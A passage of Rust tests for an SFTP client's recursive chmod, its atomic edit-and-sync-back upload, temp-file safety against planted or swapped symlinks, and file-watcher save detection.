    fn set_mode(fx: &crate::sftp::testkit::Fixture, virt: &str, mode: u32) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(fx.path(virt), std::fs::Permissions::from_mode(mode)).unwrap();
    }

    /// `/t` (0755) holds `f` (0644), `d` (0755) with `d/g` (0644), and `ln`, a
    /// link to `/outside` (0755), on a server that leaves the type bits out.
    #[cfg(unix)]
    async fn untyped_tree() -> (
        crate::sftp::session::SftpSession,
        crate::sftp::testkit::Fixture,
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/t/f", b"x");
        fx.write("/t/d/g", b"y");
        fx.mkdir("/outside");
        fx.symlink("../outside", "/t/ln");
        for (virt, mode) in [
            ("/t", 0o755),
            ("/t/d", 0o755),
            ("/outside", 0o755),
            ("/t/f", 0o644),
            ("/t/d/g", 0o644),
        ] {
            set_mode(&fx, virt, mode);
        }
        fx.knobs.lock().unwrap().untyped_modes = true;
        (sftp, fx)
    }

    /// The root's STAT has no type bits, so the old code saw
    /// "not a folder", changed `/t` alone with a FILE mode and reported
    /// `changed: 1`. The root and every entry are now told apart (LSTAT,
    /// READLINK, opening as a folder) and the files-only scope is honoured.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_recursive_chmod_walks_with_its_scope_when_types_are_missing() {
        let (sftp, fx) = untyped_tree().await;
        let out = chmod_path(&sftp, "/t", 0o600, true, true, false)
            .await
            .unwrap();
        assert_eq!(fx.mode("/t/f"), 0o600);
        assert_eq!(fx.mode("/t/d/g"), 0o600);
        assert_eq!(
            fx.mode("/t"),
            0o755,
            "files-only: the folder keeps its mode"
        );
        assert_eq!(
            fx.mode("/t/d"),
            0o755,
            "files-only: the folder keeps its mode"
        );
        assert_eq!(fx.mode("/outside"), 0o755, "a link is never followed");
        assert_eq!(out["changed"], 2, "{out}");
        assert_eq!(out["skippedLinks"], 1, "{out}");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_untyped_listing_entries_are_classified_not_assumed_files() {
        let (sftp, _fx) = untyped_tree().await;
        let mut got: Vec<(String, EntryKind)> = list_remote_dir(&sftp, "/t")
            .await
            .unwrap()
            .into_iter()
            .map(|e| (e.name, e.kind))
            .collect();
        got.sort_by(|a, b| a.0.cmp(&b.0));
        assert_eq!(
            got,
            vec![
                ("d".to_string(), EntryKind::Dir),
                ("f".to_string(), EntryKind::File),
                ("ln".to_string(), EntryKind::Symlink),
            ]
        );
    }

    /// When even opening it as a folder cannot settle what the root is, a
    /// recursive request is refused with the reason instead of quietly
    /// changing the root alone; a plain change still works.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_recursive_chmod_refuses_a_root_of_unknown_type() {
        let (sftp, fx) = untyped_tree().await;
        fx.knobs.lock().unwrap().unlistable.push("/t/d".to_string());
        let err = chmod_path(&sftp, "/t/d", 0o700, true, true, true)
            .await
            .unwrap_err();
        // The renderer shows "<path>: <message>" and labels the option
        // "Recurse into subdirectories".
        assert!(!err.starts_with("/t/d"), "{err}");
        assert!(err.contains("Recurse into subdirectories"), "{err}");
        assert_eq!(fx.mode("/t/d"), 0o755, "nothing was changed");
        let out = chmod_path(&sftp, "/t/d", 0o700, false, true, true)
            .await
            .unwrap();
        assert_eq!(out["changed"], 1);
        assert_eq!(fx.mode("/t/d"), 0o700);
    }

    /// A recursive change never puts setuid/setgid/sticky on a
    /// walked file or other non-folder - folders get the full mode, the rest
    /// `mode & 0o777` - whether or not the server reports types. (The
    /// renderer splits such a mode only when the root's STAT says "folder";
    /// a 2775 folder used to make every file below it setgid.)
    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_recursive_chmod_never_spreads_special_bits_to_files() {
        for untyped in [true, false] {
            let (sftp, fx) = untyped_tree().await;
            fx.knobs.lock().unwrap().untyped_modes = untyped;
            let out = chmod_path(&sftp, "/t", 0o2775, true, true, true)
                .await
                .unwrap();
            for dir in ["/t", "/t/d"] {
                assert_eq!(fx.mode(dir), 0o2775, "{dir} untyped={untyped}");
            }
            for file in ["/t/f", "/t/d/g"] {
                assert_eq!(fx.mode(file), 0o775, "{file} untyped={untyped}");
            }
            assert_eq!(fx.mode("/outside"), 0o755, "the link target is untouched");
            assert_eq!(out["changed"], 4, "{out}");
            // A file the user picked keeps exactly the mode asked for.
            let out = chmod_path(&sftp, "/t/f", 0o4755, true, true, true)
                .await
                .unwrap();
            assert_eq!(fx.mode("/t/f"), 0o4755, "untyped={untyped}");
            assert_eq!(out["changed"], 1);
        }
    }

    /// What a READLINK or a folder probe answer means
    /// is never guessed. OpenSSH's sftp-server answers READLINK on a non-link
    /// with SSH_FX_BAD_MESSAGE (EINVAL) and OPENDIR on a file with
    /// SSH_FX_NO_SUCH_FILE (ENOTDIR); anything else unexplained is Unknown.
    #[test]
    fn ru4_probe_answers_are_never_guessed() {
        use russh_sftp::protocol::StatusCode as S;
        assert!(readlink_says_not_a_link(&status_err(S::BadMessage, "")));
        // "failure" and "no such file" are not
        // conclusive - a server that answers every READLINK with "failure"
        // says it of a link too. Those go to the REALPATH check.
        for code in [
            S::Failure,
            S::NoSuchFile,
            S::OpUnsupported,
            S::PermissionDenied,
            S::ConnectionLost,
            S::NoConnection,
        ] {
            assert!(!readlink_says_not_a_link(&status_err(code, "")), "{code:?}");
        }
        assert_eq!(folder_probe_kind(Ok(())), EntryKind::Dir);
        for code in [S::NoSuchFile, S::Failure] {
            assert_eq!(
                folder_probe_kind(Err(status_err(code, ""))),
                EntryKind::File,
                "{code:?}"
            );
        }
        for code in [
            S::PermissionDenied,
            S::OpUnsupported,
            S::BadMessage,
            S::ConnectionLost,
            S::NoConnection,
            S::Eof,
        ] {
            assert_eq!(
                folder_probe_kind(Err(status_err(code, ""))),
                EntryKind::Unknown,
                "{code:?}"
            );
        }
        let timeout = russh_sftp::client::error::Error::Timeout;
        assert_eq!(folder_probe_kind(Err(timeout)), EntryKind::Unknown);
    }

    /// An untyped entry whose LSTAT fails is left alone like
    /// any other entry of unknown type (it used to be `Other`, which a
    /// recursive chmod changes with the files' mode).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_untyped_entry_whose_lstat_fails_is_left_alone() {
        let (sftp, fx) = untyped_tree().await;
        fx.knobs
            .lock()
            .unwrap()
            .lstat_refused
            .push("/t/d".to_string());
        let kinds: Vec<(String, EntryKind)> = list_remote_dir(&sftp, "/t")
            .await
            .unwrap()
            .into_iter()
            .map(|e| (e.name, e.kind))
            .collect();
        assert!(
            kinds.contains(&("d".to_string(), EntryKind::Unknown)),
            "{kinds:?}"
        );
        let out = chmod_path(&sftp, "/t", 0o700, true, true, true)
            .await
            .unwrap();
        assert_eq!(fx.mode("/t/d"), 0o755, "{out}");
        assert!(out["failed"].to_string().contains("/t/d"), "{out}");
    }

    /// An entry the walk cannot classify is left alone and reported, never
    /// given a file's mode on a guess.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru4_recursive_chmod_leaves_entries_of_unknown_type_alone() {
        let (sftp, fx) = untyped_tree().await;
        fx.knobs.lock().unwrap().unlistable.push("/t/d".to_string());
        let out = chmod_path(&sftp, "/t", 0o640, true, true, false)
            .await
            .unwrap();
        assert_eq!(fx.mode("/t/f"), 0o640);
        assert_eq!(fx.mode("/t/d"), 0o755, "unknown type: unchanged");
        assert_eq!(out["changed"], 1, "{out}");
        assert!(out["failed"].to_string().contains("/t/d"), "{out}");
    }

    // ─── The edit's temporary remote file ──────────

    /// Names in the test server's `dir` that are edit temp files.
    #[cfg(unix)]
    fn temps_in(fx: &crate::sftp::testkit::Fixture, dir: &str) -> Vec<String> {
        std::fs::read_dir(fx.path(dir))
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|name| name.contains(EDIT_TMP_SUFFIX))
            .collect()
    }

    /// The edit temp file the last upload opened (from the server's log).
    #[cfg(unix)]
    fn opened_temp(fx: &crate::sftp::testkit::Fixture) -> String {
        fx.ops()
            .iter()
            .rev()
            .filter_map(|op| op.strip_prefix("open "))
            .filter_map(|rest| rest.split(' ').next())
            .find(|path| path.contains(EDIT_TMP_SUFFIX))
            .map(str::to_string)
            .expect("an edit temp file was opened")
    }

    /// What `path` is on the test server: "link", "file" or "missing".
    #[cfg(unix)]
    fn kind_of(fx: &crate::sftp::testkit::Fixture, path: &str) -> &'static str {
        match std::fs::symlink_metadata(fx.path(path)) {
            Ok(md) if md.file_type().is_symlink() => "link",
            Ok(_) => "file",
            Err(_) => "missing",
        }
    }

    /// Something already at the temp name - a link to another file, or
    /// someone's regular file in a shared folder. The save used to open it with
    /// CREATE|TRUNCATE (writing THROUGH the link into its target, or truncating
    /// the file), then delete the real file and rename the link into its place.
    /// Now it refuses cleanly and touches none of the three.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_an_edit_save_never_writes_through_a_planted_temp_file() {
        for planted_link in [true, false] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.write("/srv/report.txt", b"original");
            fx.write("/srv/victim", b"victim data");
            let tmp = "/srv/report.txt.sshspan-tmp-fixed";
            if planted_link {
                fx.symlink("victim", tmp);
            } else {
                fx.write(tmp, b"someone else's file");
            }
            let local = LocalDir::new();
            let staged = local.0.join("staged.txt");
            std::fs::write(&staged, b"my edit").unwrap();

            let err = upload_edited_file_as(&sftp, &staged, "/srv/report.txt", None, tmp)
                .await
                .expect_err("something is in the way");

            assert!(err.contains("in the way"), "link={planted_link}: {err}");
            assert_eq!(fx.read("/srv/report.txt"), b"original");
            assert_eq!(kind_of(&fx, "/srv/report.txt"), "file");
            assert_eq!(fx.read("/srv/victim"), b"victim data");
            if planted_link {
                assert_eq!(kind_of(&fx, tmp), "link");
            } else {
                assert_eq!(fx.read(tmp), b"someone else's file");
            }
        }
    }

    /// The temp file swapped for a link between our CLOSE and our RENAME (same
    /// size, so a size check alone does not notice): it is not renamed into the
    /// real file's place.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_an_edit_temp_swapped_for_a_link_is_not_renamed_into_place() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/report.txt", b"original");
        fx.write("/srv/victim", b"VICTIM!");
        let tmp = "/srv/report.txt.sshspan-tmp-fixed";
        fx.knobs.lock().unwrap().swap_for_link_on_close = Some((tmp.into(), "victim".into()));
        let local = LocalDir::new();
        let staged = local.0.join("staged.txt");
        std::fs::write(&staged, b"my edit").unwrap();

        let err = upload_edited_file_as(&sftp, &staged, "/srv/report.txt", None, tmp)
            .await
            .expect_err("the temp file is no longer ours");

        assert!(err.contains("not a regular file"), "{err}");
        assert_eq!(fx.read("/srv/report.txt"), b"original");
        assert_eq!(kind_of(&fx, "/srv/report.txt"), "file");
        assert_eq!(fx.read("/srv/victim"), b"VICTIM!");
    }

    /// Each save uses a fresh, unguessable temp name next to the target, so
    /// nothing can be planted for it in advance.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_edit_temp_names_are_fresh_and_unguessable() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v0");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        for content in [&b"v1"[..], b"v2, longer"] {
            std::fs::write(&staged, content).unwrap();
            upload_edited_file(&sftp, &staged, "/srv/app.conf", None)
                .await
                .unwrap();
        }
        let temps: Vec<String> = fx
            .ops()
            .iter()
            .filter_map(|op| op.strip_prefix("open "))
            .filter_map(|rest| rest.split(' ').next())
            .filter(|path| path.contains(EDIT_TMP_SUFFIX))
            .map(str::to_string)
            .collect();
        assert_eq!(temps.len(), 2, "{:?}", fx.ops());
        assert_ne!(temps[0], temps[1], "a predictable name can be planted");
        for t in &temps {
            let random = t
                .strip_prefix("/srv/app.conf.sshspan-tmp-")
                .unwrap_or_else(|| panic!("{t}"));
            assert!(
                random.len() >= 16 && random.chars().all(|c| c.is_ascii_hexdigit()),
                "{t}"
            );
        }
        assert_eq!(fx.read("/srv/app.conf"), b"v2, longer");
    }

    // ─── The remote temp file of a failed edit upload ───────────

    /// A server on Windows (Win32-OpenSSH) will not delete a file that is
    /// still open. A failed upload deleted its temp file while our handle
    /// was still open, so the cleanup failed there and the temp file stayed.
    /// The handle is closed first.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_failed_edit_upload_closes_its_temp_file_before_deleting_it() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"precious original");
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.write_fail_at = Some(0);
            knobs.refuse_remove_open = true;
        }
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, vec![b'x'; 100_000]).unwrap();

        let err = upload_edited_file(&sftp, &staged, "/srv/app.conf", None)
            .await
            .expect_err("the write is refused");

        let tmp = opened_temp(&fx);
        assert!(
            temps_in(&fx, "/srv").is_empty(),
            "temp file left behind: {err} {:?}",
            fx.ops()
        );
        assert!(!err.contains("left at"), "{err}");
        let ops = fx.ops();
        let closed = ops.iter().position(|op| op == &format!("close {tmp}"));
        let removed = ops.iter().rposition(|op| op == &format!("remove {tmp}"));
        assert!(
            matches!((closed, removed), (Some(c), Some(r)) if c < r),
            "close must come before the delete: {ops:?}"
        );
        assert_eq!(fx.read("/srv/app.conf"), b"precious original");
    }

    /// One retry for a temp file another process briefly holds; a lasting
    /// refusal still names the leftover (see the test above it).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_deleting_the_temp_file_of_a_failed_edit_upload_is_retried_once() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"precious original");
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.write_fail_at = Some(0);
            knobs.remove_refusals_left = 1;
        }
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, vec![b'x'; 100_000]).unwrap();

        let err = upload_edited_file(&sftp, &staged, "/srv/app.conf", None)
            .await
            .expect_err("the write is refused");

        assert!(temps_in(&fx, "/srv").is_empty(), "{err}");
        assert!(!err.contains("left at"), "{err}");
        let removes = fx
            .ops()
            .iter()
            .filter(|op| op.starts_with("remove "))
            .count();
        assert_eq!(removes, 2, "{:?}", fx.ops());
    }

    // ─── edit and sync back (A7-19) ──────────────────────────────────────────

    fn watch_event(kind: notify::EventKind, paths: &[&str]) -> notify::Event {
        let mut event = notify::Event::new(kind);
        for p in paths {
            event = event.add_path(PathBuf::from(p));
        }
        event
    }

    /// Which directory events count as "the staged file was saved". The watch
    /// is on the DIRECTORY so atomic-save editors (write a temp, rename it over
    /// the original) are seen; renaming the file AWAY, deleting it and
    /// metadata/access noise are not saves.
    #[test]
    fn edit_triggers_cover_atomic_saves_and_ignore_noise() {
        use notify::event::{
            AccessKind, AccessMode, CreateKind, DataChange, MetadataKind, ModifyKind, RemoveKind,
            RenameMode,
        };
        use notify::EventKind::{Access, Create, Modify, Remove};
        let staged = std::ffi::OsStr::new("abc12345-notes.uuid.txt");
        let file = "/tmp/sshspan-edit/abc12345-notes.uuid.txt";
        let other = "/tmp/sshspan-edit/someone-else.txt";
        let tmp = "/tmp/sshspan-edit/.abc12345.tmp";

        // Saves: in-place writes...
        for kind in [
            Modify(ModifyKind::Data(DataChange::Content)),
            Modify(ModifyKind::Data(DataChange::Any)),
            Modify(ModifyKind::Any),
            // ...and the atomic-replace family: the file (re)created, or
            // renamed INTO place.
            Create(CreateKind::File),
            Modify(ModifyKind::Name(RenameMode::To)),
            Modify(ModifyKind::Name(RenameMode::Any)),
        ] {
            assert!(
                is_edit_trigger(&watch_event(kind, &[file]), staged),
                "{kind:?} on the staged file is a save"
            );
        }
        // `[from, to]`: renaming a temp over the staged file.
        assert!(is_edit_trigger(
            &watch_event(Modify(ModifyKind::Name(RenameMode::Both)), &[tmp, file]),
            staged
        ));

        // Not saves.
        for kind in [
            Modify(ModifyKind::Metadata(MetadataKind::Any)),
            Modify(ModifyKind::Name(RenameMode::From)),
            Remove(RemoveKind::File),
            Access(AccessKind::Close(AccessMode::Write)),
            notify::EventKind::Any,
        ] {
            assert!(
                !is_edit_trigger(&watch_event(kind, &[file]), staged),
                "{kind:?} on the staged file is not a save"
            );
        }
        // The staged file renamed away to a backup (`[from, to]` the other way).
        assert!(!is_edit_trigger(
            &watch_event(
                Modify(ModifyKind::Name(RenameMode::Both)),
                &[file, "/tmp/sshspan-edit/backup~"]
            ),
            staged
        ));
        // Other files in the shared staging directory never trigger this watch.
        assert!(!is_edit_trigger(
            &watch_event(Create(CreateKind::File), &[other]),
            staged
        ));
        assert!(!is_edit_trigger(
            &watch_event(Create(CreateKind::File), &[]),
            staged
        ));
    }

    /// The finding's "suspected" half, run against the real file watcher
    /// (inotify): a watch on the FILE misses an atomic save - the rename
    /// replaces the inode it watches - while a watch on the DIRECTORY sees it.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_directory_watch_sees_an_atomic_save_that_a_file_watch_misses() {
        use notify::Watcher;
        use std::sync::mpsc;
        use std::time::Duration;

        let dir = std::env::temp_dir().join(format!("sshspan-watch-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let staged = dir.join("staged.txt");
        std::fs::write(&staged, b"v0").unwrap();
        let name = staged.file_name().unwrap().to_os_string();

        let (file_tx, file_rx) = mpsc::channel();
        let mut file_watch =
            notify::recommended_watcher(move |ev: notify::Result<notify::Event>| {
                let _ = file_tx.send(ev);
            })
            .unwrap();
        file_watch
            .watch(&staged, notify::RecursiveMode::NonRecursive)
            .unwrap();
        let (dir_tx, dir_rx) = mpsc::channel();
        let mut dir_watch =
            notify::recommended_watcher(move |ev: notify::Result<notify::Event>| {
                let _ = dir_tx.send(ev);
            })
            .unwrap();
        dir_watch
            .watch(&dir, notify::RecursiveMode::NonRecursive)
            .unwrap();

        // An atomic save: write a temp file, rename it over the original...
        std::fs::write(dir.join(".staged.tmp"), b"v1").unwrap();
        std::fs::rename(dir.join(".staged.tmp"), &staged).unwrap();
        // ...and the editor's NEXT save (an in-place write to the new file).
        std::thread::sleep(Duration::from_millis(100));
        std::fs::write(&staged, b"v2 - saved again").unwrap();

        // The directory watch must report a save; wait for it rather than for a
        // fixed time (the positive half is the one a slow machine could fail).
        // The limit only bounds a failure, wide for a loaded machine.
        let mut dir_events: Vec<notify::Event> = Vec::new();
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        while std::time::Instant::now() < deadline
            && !dir_events.iter().any(|e| is_edit_trigger(e, &name))
        {
            if let Ok(Ok(ev)) = dir_rx.recv_timeout(Duration::from_millis(100)) {
                dir_events.push(ev);
            }
        }
        assert!(
            dir_events.iter().any(|e| is_edit_trigger(e, &name)),
            "the directory watch must see the save: {dir_events:?}"
        );
        // The file watch followed the replaced inode: it never saw the new
        // content being written. (Absence can only be violated by an event
        // arriving, so a short settle time cannot make this flaky.)
        std::thread::sleep(Duration::from_millis(300));
        let file_events: Vec<notify::Event> = file_rx.try_iter().flatten().collect();
        assert!(
            !file_events.iter().any(|e| matches!(
                e.kind,
                notify::EventKind::Modify(notify::event::ModifyKind::Data(_))
            )),
            "a watch on the file should have missed the second save: {file_events:?}"
        );
        drop((file_watch, dir_watch));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A notify error used to be dropped on the floor (`let Ok(event) = res
    /// else { return }`): a watcher that died looked exactly like "no saves".
    /// (A queue overflow is NOT such an error in notify 7 - see
    /// `ru6a_a_watcher_overflow_is_a_rescan_not_an_error`.)
    #[test]
    fn watcher_errors_are_surfaced_not_swallowed() {
        use notify::event::{CreateKind, EventKind};
        let staged = std::ffi::OsStr::new("a.txt");

        let err = watch_verdict(
            Err(notify::Error::generic("the watched folder was removed")),
            staged,
        )
        .expect_err("a watcher error must reach the caller");
        assert!(err.contains("the watched folder was removed"), "{err}");

        let save = watch_event(EventKind::Create(CreateKind::File), &["/d/a.txt"]);
        assert_eq!(watch_verdict(Ok(save), staged), Ok(WatchVerdict::Save));
        let other = watch_event(EventKind::Create(CreateKind::File), &["/d/b.txt"]);
        assert_eq!(
            watch_verdict(Ok(other), staged),
            Ok(WatchVerdict::Unrelated)
        );
    }

    /// The event names its edit session, and a conflict says
    /// what the server holds now.
    #[test]
    fn edit_sync_events_report_success_failure_conflict_and_reload() {
        let event = |outcome| edit_sync_event("sess", "edit-1", "/etc/app.conf", &outcome);
        let base = |fields: serde_json::Value| {
            let mut v = serde_json::json!({
                "sessionId": "sess", "editId": "edit-1", "remote": "/etc/app.conf",
            });
            v.as_object_mut()
                .unwrap()
                .extend(fields.as_object().unwrap().clone());
            v
        };
        assert_eq!(
            event(SyncOutcome::Uploaded),
            base(serde_json::json!({ "ok": true }))
        );
        assert_eq!(
            event(SyncOutcome::Failed("upload failed: boom".into())),
            base(serde_json::json!({ "ok": false, "error": "upload failed: boom" }))
        );
        let conflict = |reason, remote| SyncOutcome::Conflict {
            name: "app.conf".into(),
            conflict: PendingConflict {
                id: "c-1".into(),
                local: String::new(),
                reason,
                remote,
                remote_sha256: None,
            },
        };
        let stamp = RemoteStamp {
            size: Some(12),
            mtime: Some(1_700_000_000),
        };
        assert_eq!(
            event(conflict(ConflictReason::Changed, stamp)),
            base(serde_json::json!({
                "ok": false,
                "conflict": true,
                "conflictId": "c-1",
                "reason": "changed",
                "error": "app.conf changed on the server since you opened it - choose Overwrite or Reload.",
                "remoteSize": 12,
                "remoteModifiedMs": 1_700_000_000_000i64,
            }))
        );
        assert_eq!(
            event(conflict(ConflictReason::Deleted, RemoteStamp::default())),
            base(serde_json::json!({
                "ok": false,
                "conflict": true,
                "conflictId": "c-1",
                "reason": "deleted",
                "error": "app.conf was deleted on the server since you opened it - choose Overwrite to put your copy back, or close it.",
                "remoteSize": null,
                "remoteModifiedMs": null,
            }))
        );
        let unverifiable = event(conflict(
            ConflictReason::Unverifiable,
            RemoteStamp::default(),
        ));
        assert_eq!(unverifiable["reason"], "unverifiable");
        assert!(
            unverifiable["error"]
                .as_str()
                .is_some_and(|e| e.contains("cannot tell whether app.conf changed")),
            "{unverifiable}"
        );
        assert_eq!(
            event(SyncOutcome::Reloaded),
            base(serde_json::json!({ "ok": true, "reloaded": true }))
        );
    }

    /// One save fires a burst of events. Only the LAST one of a burst may
    /// upload (the rest are told they were superseded) - the old code started
    /// an upload per event, so one save raced two or three of them.
    #[tokio::test]
    async fn debounce_lets_only_the_last_event_of_a_burst_upload() {
        let debounce = Arc::new(EditDebounce::new(std::time::Duration::from_millis(500)));
        let mut tasks = Vec::new();
        for _ in 0..3 {
            let d = debounce.clone();
            tasks.push(tokio::spawn(async move { d.settle().await }));
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        let mut winners = Vec::new();
        for t in tasks {
            winners.push(t.await.unwrap());
        }
        assert_eq!(
            winners.iter().filter(|w| w.is_some()).count(),
            1,
            "{winners:?}"
        );
        assert!(
            winners[2].is_some(),
            "the newest event is the one that uploads"
        );
        // A later, separate save settles on its own.
        assert!(debounce.settle().await.is_some());
    }

    /// An `EditSync` over `sftp` writing `target`, events collected in the
    /// list - set up the way `sftp_open_for_edit` leaves one: the baseline is
    /// the remote file as it is now, and the server is taken to hold what
    /// `synced_content` hashes to (`None`: unknown).
    #[cfg(unix)]
    async fn edit_sync_with(
        sftp: crate::sftp::session::SftpSession,
        local: &std::path::Path,
        target: &str,
        mode: Option<u32>,
        synced_content: Option<&[u8]>,
    ) -> (Arc<EditSync>, Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        edit_sync_settling_in(
            sftp,
            local,
            target,
            mode,
            synced_content,
            std::time::Duration::from_millis(80),
        )
        .await
    }

    /// [`edit_sync_with`] whose saves settle after `window` (80 ms there).
    #[cfg(unix)]
    async fn edit_sync_settling_in(
        sftp: crate::sftp::session::SftpSession,
        local: &std::path::Path,
        target: &str,
        mode: Option<u32>,
        synced_content: Option<&[u8]>,
        window: std::time::Duration,
    ) -> (Arc<EditSync>, Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        use sha2::{Digest, Sha256};
        let events = Arc::new(std::sync::Mutex::new(Vec::new()));
        let sink = events.clone();
        let baseline = sftp
            .metadata(target)
            .await
            .map(|md| RemoteStamp::of(&md))
            .unwrap_or_default();
        let synced = synced_content.map(|c| format!("{:x}", Sha256::digest(c)));
        let sync = Arc::new(EditSync {
            sftp: Arc::new(sftp),
            session_id: "sess".into(),
            edit_id: "edit-1".into(),
            remote: "/link.conf".into(),
            target: target.into(),
            staged: crate::sftp::StagedCopy::new(local.to_path_buf()),
            mode,
            emit: Arc::new(move |payload| sink.lock().unwrap().push(payload)),
            stopped: std::sync::atomic::AtomicBool::new(false),
            closing: std::sync::atomic::AtomicUsize::new(0),
            debounce: EditDebounce::new(window),
            upload_lock: tokio::sync::Mutex::new(()),
            baseline: std::sync::Mutex::new(baseline),
            synced: std::sync::Mutex::new(synced),
            pending: std::sync::Mutex::new(None),
            retry: SyncRetry::default(),
        });
        (sync, events)
    }

    /// A hook run inside a Reload, and the edit id it is for.
    type ReloadHook = (String, Box<dyn FnOnce() + Send>);

    /// Hooks run inside a Reload right after its download (see
    /// `EditSync::resolve`), keyed by edit id: a test lands an "editor save"
    /// in exactly that window.
    static RELOAD_HOOKS: std::sync::Mutex<Vec<ReloadHook>> = std::sync::Mutex::new(Vec::new());

    thread_local! {
        /// Path resolutions (`canonical`, `system_path`) on this thread: the
        /// tests run in parallel, so each counts only its own.
        static RESOLUTIONS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
    }

    pub(super) fn count_resolution() {
        RESOLUTIONS.with(|n| n.set(n.get() + 1));
    }

    #[cfg(unix)]
    fn reset_resolutions() {
        RESOLUTIONS.with(|n| n.set(0));
    }

    #[cfg(unix)]
    fn resolutions() -> usize {
        RESOLUTIONS.with(|n| n.get())
    }

    /// `(local path, step)` as `download_to_hashed` reaches them ("fsync" once
    /// the staged copy is on disk, "rename" just before it replaces `local`).
    static DOWNLOAD_STEPS: std::sync::Mutex<Vec<(String, &'static str)>> =
        std::sync::Mutex::new(Vec::new());

    pub(super) fn note_download_step(local: &str, step: &'static str) {
        DOWNLOAD_STEPS
            .lock()
            .unwrap()
            .push((local.to_string(), step));
    }

    /// The steps recorded for downloads into `local`, in order.
    #[cfg(unix)]
    fn download_steps(local: &str) -> Vec<&'static str> {
        DOWNLOAD_STEPS
            .lock()
            .unwrap()
            .iter()
            .filter(|(path, _)| path == local)
            .map(|(_, step)| *step)
            .collect()
    }

    pub(super) fn run_reload_hook(edit_id: &str) {
        let hook = {
            let mut hooks = RELOAD_HOOKS.lock().unwrap();
            hooks
                .iter()
                .position(|(id, _)| id == edit_id)
                .map(|i| hooks.remove(i).1)
        };
        if let Some(hook) = hook {
            hook();
        }
    }

    /// [`edit_sync_with`] for a session that knows nothing about the content.
    #[cfg(unix)]
    async fn edit_sync(
        sftp: crate::sftp::session::SftpSession,
        local: &std::path::Path,
        target: &str,
        mode: Option<u32>,
    ) -> (Arc<EditSync>, Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        edit_sync_with(sftp, local, target, mode, None).await
    }

    #[cfg(unix)]
    fn tmp_opens(fx: &crate::sftp::testkit::Fixture) -> usize {
        fx.ops()
            .iter()
            .filter(|op| op.starts_with("open ") && op.contains(EDIT_TMP_SUFFIX))
            .count()
    }

    /// The upload never touches the live file until a complete copy exists:
    /// it goes to a temp name, is renamed over the original, and the original's
    /// permission bits survive the new inode.
    #[cfg(unix)]
    #[tokio::test]
    async fn edit_upload_swaps_a_complete_copy_in_and_keeps_the_mode() {
        use std::os::unix::fs::PermissionsExt;
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/deploy.sh", b"old");
        std::fs::set_permissions(
            fx.path("/srv/deploy.sh"),
            std::fs::Permissions::from_mode(0o750),
        )
        .unwrap();
        let local = LocalDir::new();
        let staged = local.0.join("staged.sh");
        std::fs::write(&staged, b"#!/bin/sh\necho new\n").unwrap();

        let up = upload_edited_file(&sftp, &staged, "/srv/deploy.sh", Some(0o750))
            .await
            .expect("upload");

        assert_eq!(up.bytes, 19);
        assert_eq!(up.stamp.size, Some(19), "the new file's own stamp");
        assert_eq!(fx.read("/srv/deploy.sh"), b"#!/bin/sh\necho new\n");
        assert_eq!(
            fx.mode("/srv/deploy.sh"),
            0o750,
            "executable bit must survive"
        );
        assert!(temps_in(&fx, "/srv").is_empty(), "no temp file left behind");
        let ops = fx.ops();
        assert!(
            ops[0].starts_with("open /srv/deploy.sh.sshspan-tmp"),
            "the first thing written is the temp file: {ops:?}"
        );
        assert!(
            !ops.iter().any(|op| op.starts_with("open /srv/deploy.sh ")),
            "the live file must never be opened for writing: {ops:?}"
        );
        assert!(
            ops.last().unwrap().starts_with("posix-rename "),
            "it is there all the time: {ops:?}"
        );
    }

    /// The failure the finding describes: the connection drops mid-sync. The
    /// live file is untouched, the temp copy is cleaned up, and the error is
    /// reported (it used to be swallowed after truncating the original).
    #[cfg(unix)]
    #[tokio::test]
    async fn failed_edit_upload_leaves_the_remote_file_untouched() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"precious original");
        fx.knobs.lock().unwrap().write_fail_at = Some(0);
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, vec![b'x'; 100_000]).unwrap();

        let err = upload_edited_file(&sftp, &staged, "/srv/app.conf", None)
            .await
            .expect_err("the write is refused");

        assert!(!err.is_empty());
        assert_eq!(fx.read("/srv/app.conf"), b"precious original");
        assert!(
            temps_in(&fx, "/srv").is_empty(),
            "partial temp file removed"
        );
        // The cleanup worked, so the message must not claim otherwise.
        assert!(!err.contains("left at"), "{err}");
    }

